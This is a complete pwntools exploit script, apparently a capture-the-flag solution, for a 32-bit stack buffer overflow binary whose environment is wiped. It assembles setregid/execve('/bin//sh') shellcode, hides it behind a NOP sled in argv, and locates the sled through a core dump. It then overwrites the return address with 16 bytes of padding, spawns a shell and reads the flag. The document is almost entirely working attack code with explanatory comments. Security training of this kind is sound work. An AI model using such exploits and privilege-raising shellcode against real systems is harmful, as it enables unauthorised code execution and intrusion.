from pwn import *
import os, re

DEBUG = False
elf = ELF('./stack-ovfl-no-envp-32')
context.arch = 'i386'

# I defined the shellcode to handle getegid, setregid, and execve.

shellcode = asm('''
    .att_syntax
    .att_mnemonic
    
    push $50
    pop %eax
    int $0x80

    mov %eax, %ebx
    mov %eax, %ecx
    push $71
    pop %eax
    int $0x80

    xor %edx, %edx
    push %edx
    push $0x68732f6e
    push $0x69622f2f
    
    mov %esp, %ebx
    xor %ecx, %ecx
    push $11
    pop %eax
    int $0x80
''')

# Since the program wipes the environment, I placed my shellcode
#   inside the command-line arguments (argv) instead. I prepended a
#   1000-byte NOP sled to create a large landing zone on the stack.

arg_payload = b'\x90' * 1000 + shellcode

# I ran the program with my payload in the arguments and an empty environment
#   to trigger a crash. This generated a core file that I used to find
#   the exact memory address of my NOP sled.

io = elf.process(argv=[elf.path, arg_payload], env={}, setuid=False)
io.sendline(cyclic(1000))
io.wait()
core = io.corefile

# I used the core file to locate the address of the NOP sled on the stack,
#   then I removed the core file to keep the environment clean.

buffer_address = core.stack.find(b'\x90' * 500)
os.unlink(core.path)

if DEBUG:
    context.log_level = 'DEBUG'
    context.terminal = ['tmux', 'splitw', '-h']
    io = gdb.debug([elf.path, arg_payload], env={})
else:
    io = elf.process(argv=[elf.path, arg_payload], env={})

# I constructed the final payload with 16 bytes of padding to reach the
#   return address, then appended the address of my shellcode in argv.
#   This forces the program to jump into the NOP sled when the function returns.

payload = b'A' * 16
payload += p32(buffer_address)
io.sendlineafter(b'name: \n', payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
